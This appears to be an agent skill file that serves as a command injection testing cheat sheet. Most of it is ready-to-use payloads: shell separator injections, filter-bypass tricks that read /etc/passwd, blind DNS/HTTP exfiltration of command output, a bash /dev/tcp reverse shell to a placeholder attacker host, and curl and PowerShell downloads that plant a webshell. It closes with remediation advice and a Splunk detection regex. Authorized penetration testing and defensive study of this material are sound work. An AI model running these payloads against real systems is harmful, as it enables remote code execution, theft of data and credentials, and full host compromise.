---
name: command-injection
description: "OS command injection testing. Use when input may reach a shell (ping/nslookup/host, image/PDF/convert, exec/system calls, filenames, archive/export features) — including blind cases."
metadata:
  user-invocable: "true"
---

# Command Injection

## Shortcut

- On any param that might reach a shell, append a separator + command: `; id`, `| id`, `$(id)`, `` `id` ``.
- No reflected output? Go blind: time delay (`; sleep 10`) or OOB (DNS/HTTP to Collaborator/interactsh).
- Chars filtered? Use `${IFS}` for spaces, quotes/backslashes/`$()` to break up words, wildcards, hex.
- Confirm with a unique computed marker, then escalate to a reverse shell (in scope only).

## Mechanisms

Command (shell) injection occurs when an application passes unsanitized user input to an OS command interpreter (`system`, `exec`, `popen`, backticks, `Runtime.exec`, `child_process`). The shell treats injected metacharacters as command syntax, letting the attacker run arbitrary OS commands as the web/service user — frequently a direct path to full host compromise.

### Types [added]

- **In-band (results-based)**: command output is reflected in the response.
- **Blind time-based**: no output; infer success/data from induced delays.
- **Blind out-of-band (OOB)**: exfiltrate via DNS/HTTP callbacks.
- **Argument injection**: can't add a new command, but can inject dangerous flags into an existing one.

```mermaid
graph TD
    CMDi[Command Injection] --> InBand[In-band / Results]
    CMDi --> Blind[Blind]
    CMDi --> Arg[Argument Injection]

    Blind --> Time[Time-based]
    Blind --> OOB[Out-of-band DNS/HTTP]

    CMDi --> OS1[Linux/Unix: ; | && $() ` IFS]
    CMDi --> OS2["Windows: & && | %VAR% cmd/powershell"]

    style CMDi fill:#b7b,stroke:#333,color:#333
    style Blind fill:#9f9,stroke:#333,color:#333
    style Arg fill:#f99,stroke:#333,color:#333
```

## Hunt

### Recon Workflow

- Flag features that shell out: ping/traceroute/nslookup/whois, DNS tools, image/PDF/video conversion (ImageMagick, ffmpeg, LibreOffice), archive/compress, backup/export, filename handling, git/SVN wrappers, SSH/SCP callers.
- Fuzz each candidate param with separators + a marker and with OOB payloads; collect hidden params with Arjun.

### Identification Techniques

- **Inline marker** (proves evaluation, not reflection):

  ```
  ;echo CMDi$((7*7))CMDi        -> look for CMDi49CMDi
  ```

- **Blind time-based** (prefix with the app's expected value, e.g. `8.8.8.8`):

  ```
  8.8.8.8; sleep 10             -> response hangs ~10s (repeat to rule out jitter)
  ```

- **Blind OOB** (confirms + leaks output):

  ```
  ; nslookup $(whoami).<collab>        host $(id|base64).<collab>
  ```

- **False positives**: a fixed delay unrelated to your payload, or an app-level error that merely echoes your input, is not execution. Require the **computed** marker, consistent timing across repeats, or an OOB callback.

### Advanced Testing Approaches

- Test every injection context: between args, inside quotes (single/double), inside a filename, inside backticks/`$()`.
- When direct execution fails, try **argument injection** and **file-write-to-webshell** (below).

## Bypass Techniques

### No spaces

```
cat${IFS}/etc/passwd        {cat,/etc/passwd}        cat</etc/passwd
X=$'cat\x20/etc/passwd'&&$X
;ls%09-al                   (tab)
# Windows substring expansion:
ping%CommonProgramFiles:~10,-18%127.0.0.1
```

### Newline / backslash-newline [added]

```
8.8.8.8%0a id               (LF injection)
8.8.8.8%0d%0a id
cmd\<newline>injected        (backslash-continued line)
```

### Break up / obfuscate command words

```
w'h'o'am'i     wh""oami     wh``oami     w\ho\am\i
who$@ami       who$()ami    echo whoami|$0
/???/??t /???/p??s??                         (wildcards)
cat ${HOME:0:1}etc${HOME:0:1}passwd          (no slash)
cat `echo -e "\x2f\x65\x74\x63\x2f\x70\x61\x73\x73\x77\x64"`   (hex)
wHoAmi                                        (Windows case-insensitive)
```

### Polyglot (fires across several quoting contexts)

```
1;sleep${IFS}9;#${IFS}';sleep${IFS}9;#${IFS}";sleep${IFS}9;#${IFS}
```

## Vulnerabilities

### Chaining separators (Linux/Unix)

Prefix with the app's expected value (e.g. `8.8.8.8`):

```
; id        | id        || id        & id        && id
`id`        $(id)       %0a id       (newline injection)
```

### Argument injection

When you can only append arguments to a fixed command, inject dangerous flags ([Argument Injection Vectors](https://sonarsource.github.io/argument-injection-vectors/)):

```
chrome '--gpu-launcher="id>/tmp/x"'
ssh '-oProxyCommand="touch /tmp/x"' a@a
curl http://attacker/ -o /var/www/shell.php          # write a webshell (see WARNING)
```

### Inside-a-command (substitution)

```
value`id`           value$(id)          value${IFS}$(id)
```

### Windows [added]

```
8.8.8.8 & whoami          8.8.8.8 && whoami          8.8.8.8 | whoami
powershell -c "iwr http://attacker/x -OutFile x"     (download)
%VAR% substring tricks for filtered chars (see No-spaces above)
```

## Chaining and Escalation

> WARNING (destructive): reverse shells and webshell writes change server state / open access. Safe first step: prove RCE with a read-only command (`id`, `hostname`, `uname -a`). Escalate to a shell/webshell only with explicit authorization, and clean up any files you drop.

- **Reverse shell** (URL-encode as needed):

  ```
  bash -c 'bash -i >& /dev/tcp/ATTACKER/4444 0>&1'
  ```

  Keep long-running jobs alive past the request: `nohup <cmd> &`.

- **Blind exfiltration** char-by-char:

  ```
  if [ $(whoami|cut -c1) = r ]; then sleep 5; fi       # timing oracle
  host $(id|base64).<collab>                           # DNS exfil
  ```

- **Pivot**: from RCE, read secrets/creds, hit cloud metadata (`169.254.169.254`), and move laterally (see ssrf/privesc workflows).

## Methodologies

### Tools

- **commix** — automated detection/exploitation: `commix -u "http://t/ping?ip=INJECT" --os-shell` (or `--technique` to pick separator/time/OOB).
- **interactsh / Burp Collaborator** — OOB DNS/HTTP confirmation for blind cases.
- **ffuf / Arjun** — fuzz params and discover hidden shell-reaching inputs.

### Testing Methodology

1. Map features that shell out; enumerate params (incl. hidden).
2. Inject a computed marker (`;echo CMDi$((7*7))CMDi`) per context.
3. No output -> time-based (`; sleep 10`) then OOB (`nslookup $(whoami).<collab>`).
4. Filtered -> apply no-space / word-break / encoding bypasses.
5. Can't add a command -> argument injection.
6. Confirm with `id`; escalate to shell only in scope.

### Cheatsheet

```
# Linux
sep:   ; | || & && %0a           subst: $(cmd) `cmd`
space: ${IFS}  <   {a,b}         read:  cat /etc/passwd
oob:   curl http://C/$(id|base64)   dns: host $(id|base64).C

# Windows
sep:   & && |                    download: powershell iwr ... -OutFile
info:  whoami  hostname  systeminfo
```

## Remediation Recommendations

- **Avoid the shell**: use APIs that take an argv array, not a command string (`execve`, `subprocess.run([...], shell=False)`, `child_process.execFile`). Never pass user input to `system`/`popen`/`os.system`/`shell=True`.
- **Validate strictly**: allowlist expected input (e.g. an IP/hostname regex) and reject everything else; don't rely on blacklisting shell metacharacters.
- **No string concatenation** into commands; pass values as separate arguments.
- **Least privilege**: run the service as a low-priv user; restrict egress so blind OOB/reverse shells fail.
- **Sandbox** heavy converters (ImageMagick/ffmpeg) and apply their security policies.

### Detection & Monitoring (Logs/SIEM) [added]

Detect shell metacharacters in parameters and anomalous child processes from web services.

**Splunk** (web access logs):

```spl
index=web sourcetype=access_combined
| regex uri="(?i)(%3B|;|%7C|\||%60|`|\$\(|\$\{IFS|%0a|&&|nslookup|whoami|/etc/passwd|bash -i|/dev/tcp)"
| table _time, src_ip, uri, http_user_agent, status
```

**Host/EDR**: alert when the web/app process (`php-fpm`, `node`, `java`, `nginx`) spawns `sh`/`bash`/`cmd`/`powershell`/`nslookup`/`curl` — web servers rarely fork shells legitimately. Monitor outbound DNS/HTTP from app hosts for OOB exfil.

### Compliance & Regulatory Context [added]

- **OWASP Top 10 2021**: A03:2021 — Injection.
- **OWASP ASVS 4.0**: V5.3.8 — protection against OS command injection.
- **PCI DSS 4.0**: Req 6.2.4 — protect against injection attacks.
- **NIST 800-53**: SI-10 (Input Validation).
- **CWE-78**: Improper Neutralization of Special Elements used in an OS Command.

### Threat Intelligence Integration [added]

- **MITRE ATT&CK**: T1190 (Exploit Public-Facing Application) -> T1059 (Command and Scripting Interpreter).
- **CISA KEV**: many KEV entries are command-injection RCEs in network appliances/CMS — confirm the target's product/version isn't listed.
- Monitor GitHub Security Advisories / exploit-db for command-injection CVEs in the target's stack and any shelling-out dependencies (ImageMagick, ffmpeg, git).

## References

- https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Command%20Injection
- https://portswigger.net/web-security/os-command-injection
- https://sonarsource.github.io/argument-injection-vectors/
